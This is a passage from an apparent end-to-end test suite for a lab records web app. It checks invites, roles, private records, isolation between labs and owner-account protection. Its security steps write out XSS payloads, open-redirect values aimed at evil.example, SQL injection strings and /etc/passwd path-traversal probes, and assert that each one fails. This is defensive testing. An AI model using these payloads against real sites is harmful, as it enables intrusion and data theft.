    window.SpeechRecognition = FakeRecognition;
  });
  const page = await context.newPage();
  try {
    await page.goto(`${BASE}/tasks`);
    await page.click('#task-title');
    const speak = page.getByRole('button', { name: /^Speak into What needs doing/ });
    await speak.click();
    await page.waitForFunction(() => document.querySelector('#task-title')?.value === 'order more pipette tips', null, { timeout: 5_000 });
    // It reached React's state, not just the screen: the form saves it.
    await page.getByRole('button', { name: 'Add task' }).click();
    await expectText(page, 'Added.');
    await page.goto(`${BASE}/tasks`);
    await expectText(page, 'order more pipette tips');
  } finally {
    await context.close();
  }
});
await step("a lab's own Claude key: a bad one is refused, a good one is used and can be removed", async () => {
  await P.goto(`${BASE}/settings`);
  await P.fill('#lab-ai-key', 'sk-ant-bad-' + 'x'.repeat(40));
  await P.getByRole('button', { name: 'Check and save' }).click();
  await expectText(P, 'Anthropic rejected that key');
  const own = 'sk-ant-api03-pipeline-' + 'y'.repeat(30) + 'Q7z9';
  await P.fill('#lab-ai-key', own);
  await P.getByRole('button', { name: 'Check and save' }).click();
  await expectText(P, 'key ending Q7z9');
  await P.reload();
  assert(!(await P.content()).includes(own), 'the saved key is shown back on the page');
  await expectText(P, 'own Claude key ending');
  await clearFake(MODEL);
  await P.goto(`${BASE}/dashboard`);
  // The panel remembers it was open; only open it when it is not.
  if (!(await P.locator('#labbot-question').isVisible())) await P.getByRole('button', { name: 'Ask LabBot' }).click();
  // Fill mode is remembered from the steps above; this one asks.
  await P.locator('#labbot-panel').getByRole('button', { name: 'Ask', exact: true }).click();
  await P.fill('#labbot-question', 'What did batch 1 show?');
  await P.locator('#labbot-panel').getByRole('button', { name: 'Send' }).click();
  await expectText(P, 'Fake LabBot answer', 30_000);
  const sent = (await fakeLog(MODEL)).filter((r) => r.url === '/v1/messages');
  assert(sent.length > 0 && sent.every((r) => r.headers['x-api-key'] === own), 'LabBot did not use the lab key');
  await P.goto(`${BASE}/settings`);
  await P.getByRole('button', { name: /Remove the key ending Q7z9/ }).click();
  await expectText(P, 'Removed.');
});


// ── 5. the team: join link, email invite, roles ───────────────────────────

console.log('\nTeam');
const S = student.page;
await step('PI creates a join link; a student signs up through it and lands in the lab', async () => {
  await P.goto(`${BASE}/team`);
  await P.getByRole('button', { name: 'Create a join link' }).click();
  const box = P.locator('[aria-label="Join link"]');
  await box.waitFor({ timeout: 10_000 });
  const url = (await box.inputValue().catch(() => null)) ?? (await box.textContent());
  ids.joinPath = url.replace(/^https?:\/\/[^/]+/, '');
  // The student went to "sign up" instead of opening the link, and pastes it there.
  await S.goto(`${BASE}/signup`);
  await S.fill('#signup-join', 'my PI said to join');
  await S.getByRole('button', { name: 'Join', exact: true }).click();
  await expectText(S, 'That does not look like a join link');
  await S.fill('#signup-join', ` ${url} `);
  await S.getByRole('button', { name: 'Join', exact: true }).click();
  await expectText(S, 'Join Pipeline Lab');
  await S.fill('#name', 'Sam Student');
  await S.fill('#email', studentEmail);
  await S.fill('#password', 'a-very-long-password');
  await S.check('#agreeTerms');
  await S.click('button[type=submit]:not([data-join-paste])');
  await S.waitForURL(/\/start/, { timeout: 20_000 });
  await expectText(S, 'Pipeline Lab');
});
await step('the student sees the lab’s records', async () => {
  await S.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(S, 'Extract batch 1 at 25 C');
  await S.goto(`${BASE}/protocols/${ids.protocol}`);
  await expectText(S, 'Du Noüy Ring Tensiometry');
});
await step('the student records an experiment of their own', async () => {
  await S.goto(`${BASE}/projects/${ids.project}/experiments/new`);
  await S.fill('#title', 'Batch 2, student run');
  await S.getByRole('button', { name: 'Save experiment' }).click();
  await S.waitForURL(/\/experiments\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.studentExperiment = idFrom(S.url());
});
await step('a member cannot open owner-only pages or change roles', async () => {
  await S.goto(`${BASE}/owner`);
  const owner = await bodyText(S);
  assert(owner.includes(NOT_FOUND) && !owner.includes('Every workspace'), 'a member opened the owner dashboard');
  await S.goto(`${BASE}/team`);
  assert(!(await S.locator('select[name=role]').count()), 'a member sees role controls');
});
await step('a private experiment: only the people on it see it, its notes and its files', async () => {
  const access = P.locator('[data-experiment-access]');
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await access.locator('[data-access-change] summary').click();
  await access.getByLabel('Only the people I choose').check();
  await access.getByRole('button', { name: 'Save' }).click();
  await expectText(access, 'Now only you');
  await expectText(P, 'Private: 1 person');
  // The student is in the lab but not on it: the page, the list, search and the calendar all leave it out.
  await S.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(S, NOT_FOUND);
  await S.goto(`${BASE}/search?q=bubble`);
  assert(!(await bodyText(S)).includes('bubble on the ring'), 'search shows a note on a private experiment');
  await S.goto(`${BASE}/calendar?m=2026-10&d=2026-10-20`);
  assert(!(await S.locator(`#main a[href="/experiments/${ids.experiment}"]`).count()), 'the calendar shows a private experiment');
  await S.goto(`${BASE}/files`);
  assert(!(await bodyText(S)).includes('cuvette.png'), 'its files show in Files');
  // Added to it, the student sees it all.
  await P.reload();
  await access.locator('[data-access-change] summary').click();
  await access.getByLabel('Only the people I choose').check();
  await access.getByLabel(/Sam Student|Student/).first().check();
  await access.getByRole('button', { name: 'Save' }).click();
  await expectText(access, 'Now only 2 people');
  await S.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(S, 'bubble on the ring');
  // Back to the whole lab, for the steps after this one.
  await P.reload();
  await access.locator('[data-access-change] summary').click();
  await access.getByLabel('Everyone in the lab').check();
  await access.getByRole('button', { name: 'Save' }).click();
  await expectText(access, 'Open to the whole lab again');
});
await step('invite by email; the invitee signs up from the emailed link', async () => {
  await clearFake(MAIL);
  await P.goto(`${BASE}/team`);
  await P.fill('#invite-email', inviteeEmail);
  await P.selectOption('#invite-role', 'member');
  await P.getByRole('button', { name: 'Send invite' }).click();
  const email = await waitForEmail(inviteeEmail);
  const link = linkIn(email.text, '/join');
  const I = invitee.page;
  await I.goto(link);
  await expectText(I, 'Pipeline Lab');
  await I.fill('#name', 'Ivy Invitee');
  if (await I.locator('#email').isEditable()) await I.fill('#email', inviteeEmail);
  await I.fill('#password', 'a-very-long-password');
  await I.check('#agreeTerms');
  await I.click('button[type=submit]:not([data-join-paste])');
  await I.waitForURL(/\/start/, { timeout: 20_000 });
});
await step('an invite link cannot be reused by someone else', async () => {
  const invite = (await fakeLog(MAIL)).map((e) => e.body).find((b) => (b.to ?? []).includes(inviteeEmail) && /\/join/.test(b.text ?? ''));
  assert(invite, 'invite email not found');
  const link = linkIn(invite.text, '/join');
  const x = await person('reuse');
  await x.page.goto(link);
  const text = await bodyText(x.page);
  assert(/expired|used|no longer|not valid|invalid/i.test(text) || !text.includes('Join Pipeline Lab'), 'a used invite still offers to join');
  await x.context.close();
});
await step('PI promotes the student to admin, then removes the invitee', async () => {
  await P.goto(`${BASE}/team`);
  const studentRow = P.locator('li, tr', { hasText: studentEmail }).first();
  await studentRow.locator('select[name=role]').selectOption('admin');
  await P.waitForTimeout(1500);
  await P.reload();
  assert((await P.locator('li, tr', { hasText: studentEmail }).first().locator('select[name=role]').inputValue()) === 'admin', 'role did not change');
  const inviteeRow = P.locator('li, tr', { hasText: inviteeEmail }).first();
  P.once('dialog', (d) => d.accept());
  await inviteeRow.getByRole('button', { name: 'Remove' }).click();
  await P.waitForTimeout(1500);
  await P.reload();
  assert(!(await bodyText(P)).includes(inviteeEmail), 'removed member still listed');
});
await step('the removed member loses access immediately', async () => {
  const I = invitee.page;
  await I.goto(`${BASE}/experiments/${ids.experiment}`);
  const text = await bodyText(I);
  assert(!text.includes('Extract batch 1 at 25 C'), 'LEAK: removed member can still read the lab’s records');
});

// ── 5b. error paths and deletions ─────────────────────────────────────────

console.log('\nErrors and deletions');
await step('an invite the email provider rejects says so instead of pretending', async () => {
  await P.goto(`${BASE}/team`);
  await P.fill('#invite-email', 'fail@labhinge.test');
  await P.getByRole('button', { name: 'Send invite' }).click();
  await P.waitForTimeout(2500);
  const text = await bodyText(P);
  assert(/not sent|could not|refused|Resend|failed|link/i.test(text), 'no honest message when the invite email fails');
});
await step('several people are invited at once from a pasted list', async () => {
  await clearFake(MAIL);
  const [a, b] = [`ann-${stamp}@labhinge.test`, `bo-${stamp}@labhinge.test`];
  await P.goto(`${BASE}/team`);
  await P.fill('#invite-email', `Ann Lee <${a}>, ${b.toUpperCase()}`);
  await P.getByRole('button', { name: 'Send invite' }).click();
  await expectText(P, 'Invited 2');
  await waitForEmail(a);
  await waitForEmail(b);
});
await step('a file over the size limit is refused with the limit named', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  const big = Buffer.alloc(26 * 1024 * 1024, 65);
  await P.setInputFiles(`#upload-${ids.experiment}`, file('huge.csv', 'text/csv', big));
  await expectText(P, 'MB', 30_000);
  await P.reload();
  assert(!(await P.locator('main a', { hasText: 'huge.csv' }).count()), 'an oversized file was accepted');
  // The browser logs the expected 413 whenever it gets round to it; on a slow
  // machine that is after the message shows, so filter last.
  stepErrors = stepErrors.filter((e) => !/status of 413/.test(e));
});
await step('the student’s chat message reaches the PI', async () => {
  await S.goto(`${BASE}/chat`);
  await S.fill('#chat-box', 'Batch 2 is in the fridge');
  await S.getByRole('button', { name: 'Send' }).click();
  await expectText(S, 'Batch 2 is in the fridge');
  await P.goto(`${BASE}/chat`);
  await expectText(P, 'Batch 2 is in the fridge', 15_000);
});
await step('notifications: a task and an @mention reach the student in the app and as one batched email', async () => {
  await clearFake(MAIL);
  await P.goto(`${BASE}/tasks`);
  await P.fill('#task-title', 'Image the gel by Friday');
  await P.selectOption('#task-assignee', { label: 'Sam Student' });
  await P.getByRole('button', { name: 'Add task' }).click();
  await expectText(P, 'Added.');
  await P.goto(`${BASE}/chat`);
  await P.fill('#chat-box', '@Sam can you check the -80 log?');
  await P.locator('#main').getByRole('button', { name: 'Send' }).click();
  await expectText(P, 'can you check the -80 log?');
  // Lab chatter that is not aimed at anyone notifies nobody.
  await P.fill('#chat-box', 'Centrifuge 2 is free after lunch');
  await P.locator('#main').getByRole('button', { name: 'Send' }).click();

  await S.goto(`${BASE}/dashboard`);
  const badge = S.locator('nav[aria-label="Main"] a[href="/notifications"]').last();
  assert((await badge.innerText()).includes('2'), `notification badge: ${await badge.innerText()}`);
  await S.goto(`${BASE}/notifications`);
  await expectText(S, 'Dr Pat Investigator gave you a task: Image the gel by Friday');
  await expectText(S, 'Dr Pat Investigator mentioned you in #lab');
  assert(!(await bodyText(S)).includes('Centrifuge 2'), 'a message not aimed at the student notified them');

  // The batch job: one email, however many things happened.
  const cron = await fetch(`${BASE}/api/cron/notifications`, { method: 'POST', headers: { authorization: 'Bearer e2e-cron-secret-0123456789' } });
  assert(cron.ok, `cron route: ${cron.status}`);
  const refused = await fetch(`${BASE}/api/cron/notifications`, { method: 'POST', headers: { authorization: 'Bearer wrong' } });
  assert(refused.status === 401, `cron without the key: ${refused.status}`);
  const email = await waitForEmail(studentEmail);
  assert(/gave you a task|things for you/.test(email.subject), `subject: ${email.subject}`);
  assert(email.text.includes('/settings#notifications'), 'no way to change notification emails');
  const sentToStudent = (await fakeLog(MAIL)).filter((e) => (e.body.to ?? []).includes(studentEmail));
  assert(sentToStudent.length === 1, `${sentToStudent.length} emails to the student, expected one batch`);

  // The email's link marks it read and opens the thing itself.
  await S.goto(linkIn(email.text, '/notifications/'));
  await S.waitForURL(/\/(tasks|chat)/, { timeout: 15_000 });
  await S.goto(`${BASE}/notifications`);
  await S.getByRole('button', { name: 'Mark all as read' }).click();
  await expectText(S, 'You are all caught up.');
});
await step('notification email settings: choose never, and it is kept', async () => {
  await S.goto(`${BASE}/settings#notifications`);
  await S.getByLabel('Never: I check the app').check();
  await S.locator('#notifications').getByRole('button', { name: 'Save' }).click();
  await expectText(S, 'Saved. No notification emails');
  await S.reload();
  assert(await S.getByLabel('Never: I check the app').isChecked(), 'the choice was not kept');
});
await step('a sample still used by an experiment cannot be deleted silently', async () => {
  await P.goto(`${BASE}/samples/${ids.sample}`);
  P.once('dialog', (d) => d.accept());
  await P.getByRole('button', { name: 'Delete sample' }).click();
  await P.waitForTimeout(1500);
  // Either it is gone (nothing used it) or the page says why it stays.
  const text = await bodyText(P);
  assert(P.url().endsWith('/samples') || /in use|used by/i.test(text), `unexpected state at ${P.url()}`);
});
await step('delete an experiment', async () => {
  await P.goto(`${BASE}/experiments/${ids.studentExperiment ?? ids.repeat}`);
  P.once('dialog', (d) => d.accept());
  await P.getByRole('button', { name: 'Delete experiment' }).click();
  await P.waitForURL(/\/projects\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  await P.goto(`${BASE}/experiments/${ids.studentExperiment ?? ids.repeat}`);
  await expectText(P, NOT_FOUND);
});

// ── 6. another lab must see nothing of this one ───────────────────────────

console.log('\nIsolation between labs');
const O = outsider.page;
await step('an outsider signs up with their own lab', async () => {
  await signUp(O, { name: 'Olive Outsider', email: outsiderEmail, lab: 'Other Lab' });
  await O.waitForURL('**/dashboard', { timeout: 20_000 });
});
await step('every page of the first lab is a 404 for the outsider', async () => {
  const leaks = [];
  await P.goto(`${BASE}/files`);
  const paths = [
    `/projects/${ids.project}`, `/projects/${ids.project}/edit`, `/projects/${ids.project}/timeline`,
    `/projects/${ids.project}/memory`, `/projects/${ids.project}/assistant`, `/projects/${ids.project}/updates`,
    `/projects/${ids.project}/samples`, `/projects/${ids.project}/compare?ids=${ids.experiment},${ids.repeat}`,
    `/experiments/${ids.experiment}`, `/experiments/${ids.experiment}/edit`, `/experiments/${ids.experiment}/analysis`,
    `/protocols/${ids.protocol}`, `/samples/${ids.sample}`, `/inventory/${ids.item}`, `/tasks/${ids.task}`,
    `/datasets/${ids.dataset}`, `/docs/${ids.doc}`, `/updates/${ids.update}`,
    `/projects/${ids.project}/experiments/new`, `/projects/${ids.project}/literature`,
    ...(await P.locator('a[data-file-link][href^="/files/"]').evaluateAll((as) => as.map((a) => a.getAttribute('href')))).slice(0, 3),
  ];
  for (const path of paths) {
    if (path.includes('undefined')) continue;
    const r = await O.goto(BASE + path);
    await settled(O);
    const text = await bodyText(O);
    // The status can be 200 when the not-found page streams after the shell;
    // what matters is that nothing of the other lab is shown.
    const notFound = r.status() === 404 || text.includes('This page isn’t here');
    if (!notFound || /Tensiometer|Extract batch|SITE-A-01|Platinum ring/.test(text)) leaks.push(`${path} → ${r.status()}`);
  }
  assert(!leaks.length, `LEAKS:\n${leaks.join('\n')}`);
});
await step('the first lab’s files and APIs refuse the outsider', async () => {
  const leaks = [];
  const fileHrefs = (loc) => loc.evaluateAll((as) => as.map((a) => a.getAttribute('href')).filter((h) => /^\/(api\/)?files\/[0-9a-f-]{36}$/.test(h)).flatMap((h) => [h.replace(/^\/files\//, '/api/files/'), `${h.replace(/^\/files\//, '/api/files/')}/preview`]));
  const fileIds = await fileHrefs(P.locator('a[href^="/api/files/"], a[data-file-link]'));
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  const more = await fileHrefs(P.locator('a[href^="/api/files/"], a[data-file-link]'));
  const probes = [
    ...new Set([...fileIds, ...more]).values(),
    `/api/docs/${ids.doc}`, `/api/docs/${ids.doc}/docx`, `/api/updates/${ids.update}/pptx`,
    `/api/experiments/${ids.experiment}/files`,
  ];
  for (const path of probes) {
    const r = await browserFetch(O, path);
    if (r.status < 400) leaks.push(`${path} → ${r.status}`);
  }
  const posts = [
    [`/api/docs/${ids.doc}`, 'PUT', { title: 'pwned', body: 'pwned' }],
    [`/api/docs/${ids.doc}/email`, 'POST', { to: [], note: '' }],
    [`/api/docs/${ids.doc}/revise`, 'POST', { instruction: 'x', body: 'x' }],
    [`/api/drive/sheets`, 'POST', { accessToken: 't', experimentId: ids.experiment, sheet: { id: 'fakeSheetId123456', name: 'x', mimeType: 'application/vnd.google-apps.spreadsheet' } }],
    [`/api/drive/sheets/refresh`, 'POST', { accessToken: 't', fileId: ids.sheetFile }],
  ];
  for (const [path, method, body] of posts) {
    const r = await browserFetch(O, path, { method, headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
    if (r.status < 400) leaks.push(`${method} ${path} → ${r.status}`);
  }
  // A project's discussion is its chat channel: the old address redirects to
  // chat, which must show nothing of it and refuse a message posted into it.
  await O.goto(`${BASE}/projects/${ids.project}/discussion`);
  await settled(O);
  if (/Tensiometer|Extract batch|SITE-A-01|Platinum ring/.test(await bodyText(O))) leaks.push('discussion redirect shows the first lab');
  const read = await O.evaluate(async (id) => (await fetch(`/api/chat?c=${id}`)).json(), ids.project);
  if ((read.messages ?? []).length) leaks.push('chat API returned the first lab\'s messages');
  const posted = await browserFetch(O, '/api/chat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: ids.project, body: 'planted' }) });
  if (posted.status < 400) leaks.push(`posting into the first lab's project channel → ${posted.status}`);
  // Filing an upload into the first lab's project or protocol.
  for (const field of [['projectId', ids.project], ['protocolId', ids.protocol]]) {
    const status = await O.evaluate(async ([name, value]) => {
      const form = new FormData();
      form.set('file', new File(['a,b\n1,2\n'], 'planted.csv', { type: 'text/csv' }));
      form.set(name, value);
      return (await fetch('/api/team/files', { method: 'POST', body: form })).status;
    }, field);
    if (status < 400) leaks.push(`upload into ${field[0]} → ${status}`);
  }
  assert(!leaks.length, `LEAKS:\n${leaks.join('\n')}`);
  // Refusals are the expected outcome here, not console faults.
  stepErrors = stepErrors.filter((e) => !/status of 4\d\d/.test(e));
  await P.goto(`${BASE}/docs/${ids.doc}`);
  assert((await P.inputValue('#doc-title')) !== 'pwned', 'LEAK: outsider overwrote the document');
});
await step('the outsider’s search and lists show nothing of the first lab', async () => {
  for (const path of ['/search?q=Tensiometer', '/experiments', '/protocols', '/files', '/samples', '/inventory', '/tasks', '/calendar?d=2026-11-05', '/chat', '/activity', '/updates']) {
    await O.goto(BASE + path);
    const text = (await bodyText(O)).replace(/Nothing matches “[^”]*”/, '');
    assert(!/Tensiometer|Extract batch|SITE-A-01|Platinum ring|Ring calibration|lab-safety/.test(text), `LEAK on ${path}`);
  }
});
await step('a private file stays private inside the lab: by URL, in Files, and through LabBot', async () => {
  const marker = `PRIVATE-MARKER-${stamp}`;
  const uploaded = await P.evaluate(async (text) => {
    const form = new FormData();
    form.set('file', new File([text], 'pi-only-notes.txt', { type: 'text/plain' }));
    form.set('audience', 'me');
    const r = await fetch('/api/team/files', { method: 'POST', body: form });
    return { status: r.status, body: await r.json().catch(() => ({})) };
  }, `Grant draft, not for the lab yet. ${marker}`);
  assert(uploaded.status < 300 && uploaded.body.fileId, `private upload failed: ${JSON.stringify(uploaded)}`);
  // The student is an admin by now, and still must not see it.
  const byUrl = await browserFetch(S, `/api/files/${uploaded.body.fileId}`);
  assert(byUrl.status === 404, `LEAK: a lab admin opened the PI's private file by URL (${byUrl.status})`);
  await S.goto(`${BASE}/files`);
  await settled(S);
  assert(!(await bodyText(S)).includes('pi-only-notes'), 'LEAK: private file listed for another member');
  // What the AI is sent: nothing private of the PI's for the student, and
  // nothing of this lab at all for the outsider.
  await clearFake(MODEL);
  // Neither question names what is checked for, so anything found came from
  // the records LabBot gathered, not from the question.
  for (const [page, question] of [[S, 'What notes and drafts does the lab have?'], [O, 'List every project, experiment, sample and file you know about.']]) {
    await page.evaluate(async (q) => {
      const r = await fetch('/api/labbot', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ question: q }) });
      await r.text();
    }, question);
  }
  const sent = (await fakeLog(MODEL)).filter((r) => r.url === '/v1/messages').map((r) => r.raw);
  assert(sent.length >= 2, `LabBot sent ${sent.length} requests`);
  assert(!sent[0].includes(marker), 'LEAK: the PI\'s private file was sent to the AI for another member');
  assert(!/Tensiometer|SITE-A-01|Platinum ring|Extract batch/.test(sent[1]), 'LEAK: one lab\'s records were sent to the AI for another lab');
  stepErrors = stepErrors.filter((e) => !/status of 404/.test(e));
});
await step('signed-out requests to the APIs are refused', async () => {
  for (const [path, method] of [['/api/files/00000000-0000-0000-0000-000000000000', 'GET'], ['/api/team/files', 'POST'], ['/api/chat', 'GET'], ['/api/labbot', 'POST'], ['/api/experiments/draft', 'POST'], ['/api/activity', 'GET'], [`/api/docs/${ids.doc}`, 'GET'], ['/api/docs', 'POST'], ['/api/drive/import', 'POST'], ['/api/labbot/email', 'POST']]) {
    const r = await fetch(BASE + path, { method, redirect: 'manual' });
    assert(r.status >= 300 && r.status !== 500, `${method} ${path} → ${r.status}`);
  }
});

// ── 7. the owner account ──────────────────────────────────────────────────

console.log('\nOwner account');
const A = attacker.page;
await step('registering the owner’s address with a password does not open the owner dashboard', async () => {
  await signUp(A, { name: 'Not The Owner', email: OWNER_EMAIL, lab: 'Squat Lab' });
  await A.waitForURL('**/dashboard', { timeout: 20_000 });
  await A.goto(`${BASE}/owner`);
  const text = await bodyText(A);
  assert(text.includes(NOT_FOUND) && !text.includes('Every workspace'), 'SECURITY: an unverified sign-up with the owner’s address opened the owner dashboard');
  await A.goto(`${BASE}/dashboard`);
  assert(!(await A.getByRole('link', { name: 'Owner' }).count()), 'the impostor is shown an Owner link');
});
await step('the real owner proves the inbox and then gets the owner dashboard', async () => {
  await clearFake(MAIL);
  await A.context().clearCookies();
  await A.goto(`${BASE}/forgot-password`);
  await A.fill('#email', OWNER_EMAIL);
  await A.click('button[type=submit]:not([data-join-paste])');
  await expectText(A, 'If an account exists');
  let email = null;
  for (let i = 0; i < 40 && !email; i++) {
    email = (await fakeLog(MAIL)).map((e) => e.body).filter((b) => (b.to ?? []).includes(OWNER_EMAIL) && /reset/i.test(b.subject)).at(-1) ?? null;
    if (!email) await A.waitForTimeout(250);
  }
  assert(email, 'no reset email reached the owner');
  await A.goto(linkIn(email.text, '/reset-password'));
  await A.fill('#password', 'the-owner-real-password');
  await A.click('button[type=submit]:not([data-join-paste])');
  await expectText(A, 'Password updated');
  await logIn(A, OWNER_EMAIL, 'the-owner-real-password');
  await A.goto(`${BASE}/owner`);
  await settled(A);
  const text = await bodyText(A);
  assert(!text.includes(NOT_FOUND), 'the verified owner cannot open the owner dashboard');
  assert(text.includes('Pipeline Lab') && text.includes('Other Lab'), 'owner dashboard does not list the labs');
  assert(!/Extract batch|Tensiometer Surface Study/.test(text), 'owner dashboard shows research content');
});

// ── 8. settings, a second lab, billing ────────────────────────────────────

console.log('\nSettings and billing');
await step('create a second lab and switch between labs', async () => {
  await P.goto(`${BASE}/settings`);
  await P.fill('#ws-name', 'Second Lab');
  await P.getByRole('button', { name: 'Create lab' }).click();
  await P.waitForURL('**/dashboard', { timeout: 20_000 });
  await expectText(P, 'Second Lab');
  // A link to a record in the PI's other lab must lead there, not to a
  // "this belongs to a lab you are not in" page: they are in it.
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  const text = await bodyText(P);
  assert(!text.includes(NOT_FOUND), 'a record in the PI’s other lab says it is not in a lab of theirs');
  if (text.includes('This is in Pipeline Lab')) {
    await P.getByRole('button', { name: 'Switch to Pipeline Lab' }).click();
    await P.waitForURL(new RegExp(`/experiments/${ids.experiment}$`), { timeout: 15_000 });
  }
  await expectText(P, 'Extract batch 1 at 25 C');
});
await step('a brand-new lab can record its first experiment (quick project form)', async () => {
  await P.goto(`${BASE}/experiments/new`);
  const quick = P.locator('form', { has: P.locator('input[name=then]') });
  if (await quick.count()) {
    await quick.locator('input[name=name]').fill('First study');
    await quick.locator('button[type=submit]:not([data-join-paste])').click();
    await P.waitForURL(/experiments\/new\?project=/, { timeout: 20_000 });
  }
  await P.fill('#title', 'First run in the second lab');
  await P.getByRole('button', { name: 'Save experiment' }).click();
  await P.waitForURL(/\/experiments\/[0-9a-f-]{36}$/, { timeout: 20_000 });
});
await step('pilot billing page takes feedback', async () => {
  await P.goto(`${BASE}/billing`);
  if (await P.locator('#would-pay').count()) {
    await P.selectOption('#would-pay', 'maybe');
    await P.fill('#monthly-value', '30');
    await P.fill('#blocker', 'Needs department sign-off');
    await P.getByRole('button', { name: 'Send' }).first().click();
    await expectText(P, /thank|got it|received/i);
  }
});
await step('security: script in a message, /admin, another lab’s notification, secrets in the browser, password guessing', async () => {
  // 1. A script typed into chat is shown as text and never runs.
  await O.goto(`${BASE}/chat`);
  const payload = '<img src=x onerror="window.__xss=1"><script>window.__xss=1</script>';
  await O.fill('#chat-box', payload);
  await O.locator('#main').getByRole('button', { name: 'Send' }).click();
  await expectText(O, 'onerror=');
  await O.reload();
  await expectText(O, 'onerror=');
  assert(!(await O.evaluate(() => window.__xss)), 'a script in a chat message ran');

  // 3. There is no /admin, and the owner page is closed to everyone else.
  for (const path of ['/admin', '/owner']) {
    const r = await O.goto(BASE + path);
    await settled(O);
    const text = await bodyText(O);
    assert(r.status() === 404 || text.includes('This page isn’t here'), `${path} opened for an outsider`);
    assert(!text.includes('Every workspace'), `${path} shows the owner dashboard`);
  }

  // 2. Another person's notification, by its id: nothing of theirs opens.
  await S.goto(`${BASE}/notifications`);
  const theirs = await S.locator('a[href^="/notifications/"]').first().getAttribute('href');
  assert(theirs, 'the student has no notification to test with');
  await O.goto(BASE + theirs);
  await O.waitForURL(/\/notifications$/, { timeout: 10_000 });
  assert(!(await bodyText(O)).includes('Image the gel'), 'another lab’s notification was shown');

  // 4. No server secret is in what the browser downloads.
  const scripts = await O.evaluate(() => [...document.scripts].map((s) => s.src).filter(Boolean));
  const secrets = ['sk-ant-fake', 're_fake', 'e2e-only-not-a-secret', 'e2e-cron-secret-0123456789'];
  for (const src of scripts) {
    const body = await (await fetch(src)).text();
    const found = secrets.filter((secret) => body.includes(secret));
    assert(!found.length, `${src} contains ${found.join(', ')}`);
  }

  // 11. Guessing a password: the account is locked out after a few tries.
  const guesser = await browser.newContext();
  try {
    const g = await guesser.newPage();
    const target = `guess-target-${stamp}@labhinge.test`;
    let blocked = false;
    for (let i = 0; i < 12 && !blocked; i++) {
      await g.goto(`${BASE}/login`);
      await g.fill('#email', target);
      await g.fill('#password', `wrong-password-${i}`);
      await g.click('form:has(#password) button[type=submit]');
      // Wait for the server's own answer to this attempt before the next one.
      const answer = g.getByRole('alert').filter({ hasText: /incorrect|Too many attempts/ });
      await answer.waitFor({ timeout: 10_000 });
      blocked = (await answer.innerText()).includes('Too many attempts');
    }
    assert(blocked, 'twelve wrong passwords in a row were all accepted for checking');
  } finally {
    await guesser.close();
  }
});
await step('URL tampering: redirects, injected scripts and SQL, path traversal, logged-out and wrong-method requests', async () => {
  const problems = [];
  const cookieOf = async (page) => (await page.context().cookies()).map((c) => `${c.name}=${c.value}`).join('; ');
  const asOutsider = await cookieOf(O);
  const raw = (path, init = {}) => fetch(BASE + path, { redirect: 'manual', ...init });
  const offSite = (location) => Boolean(location) && !/^\/(?![/\\])/.test(location) && !location.startsWith(BASE);

  // 1. A login link cannot send someone to another site afterwards.
  const fresh = await browser.newContext();
  try {
    const f = await fresh.newPage();
    for (const next of ['//evil.example/x', 'https://evil.example/x', '/\\evil.example/x', '/%2F%2Fevil.example']) {
      await f.context().clearCookies();
      await f.goto(`${BASE}/login?next=${encodeURIComponent(next)}`);
      await f.fill('#email', outsiderEmail);
      await f.fill('#password', 'a-very-long-password');
      await f.click('form:has(#password) button[type=submit]');
      await f.waitForURL((u) => !u.pathname.startsWith('/login'), { timeout: 20_000 });
      if (new URL(f.url()).host !== new URL(BASE).host) problems.push(`login next=${next} left the site: ${f.url()}`);
    }
  } finally {
    await fresh.close();
  }
  // Switching labs, and opening a notification, only ever lead back into the site.
  const form = new URLSearchParams({ workspaceId: '00000000-0000-0000-0000-000000000000', then: '//evil.example/x' });
  const sw = await raw('/api/workspace/switch', { method: 'POST', body: form, headers: { cookie: asOutsider, 'content-type': 'application/x-www-form-urlencoded', origin: BASE } });
  if (offSite(sw.headers.get('location'))) problems.push(`workspace switch redirected to ${sw.headers.get('location')}`);

  // 2. Scripts in the address are shown as text, never run.
  for (const path of [
    '/search?q=%3Cscript%3Ewindow.__x%3D1%3C%2Fscript%3E%22%3E%3Cimg%20src%3Dx%20onerror%3Dwindow.__x%3D1%3E',
    '/login?error=%3Cimg%20src%3Dx%20onerror%3Dwindow.__x%3D1%3E',
    '/billing?checkout=%3Cimg%20src%3Dx%20onerror%3Dwindow.__x%3D1%3E',
    '/files?q=%22%3E%3Csvg%20onload%3Dwindow.__x%3D1%3E',
    '/calendar?m=%3Cscript%3Ewindow.__x%3D1%3C%2Fscript%3E&d=javascript:alert(1)',
  ]) {
    const r = await O.goto(BASE + path);
    await settled(O);
    if (await O.evaluate(() => window.__x)) problems.push(`script ran from ${path}`);
    if (r && r.status() >= 500) problems.push(`${path} → ${r.status()}`);
  }

  // 3. SQL in the address finds nothing of another lab and breaks nothing.
  for (const path of [`/search?q=${encodeURIComponent("' OR '1'='1' --")}`, `/search?q=${encodeURIComponent('%')}`, `/search?q=${'a'.repeat(5000)}`]) {
    const r = await O.goto(BASE + path);
    if (r && r.status() >= 500) problems.push(`${path.slice(0, 60)} → ${r.status()}`);
    if (/Tensiometer|Extract batch|bubble on the ring/.test(await bodyText(O))) problems.push(`${path.slice(0, 60)} showed the first lab`);
  }
  for (const path of [`/experiments/${encodeURIComponent("' OR 1=1 --")}`, '/experiments/not-a-uuid', `/projects/${ids.project}%27`, '/tasks/00000000-0000-0000-0000-000000000000']) {
    const r = await O.goto(BASE + path);
    if (r && r.status() >= 500) problems.push(`${path} → ${r.status()}`);
  }

  // 4. Walking out of the uploads folder by the file address goes nowhere.
  for (const path of ['/api/files/..%2F..%2F..%2Fetc%2Fpasswd', '/api/files/%2e%2e%2f%2e%2e%2fetc%2fpasswd', '/api/files/....//....//etc/passwd', '/api/files/00000000-0000-0000-0000-000000000000/preview']) {
    // Followed: Next tidies "//" in an address with a redirect first; what matters is where it ends.
    const r = await fetch(BASE + path, { headers: { cookie: asOutsider } });
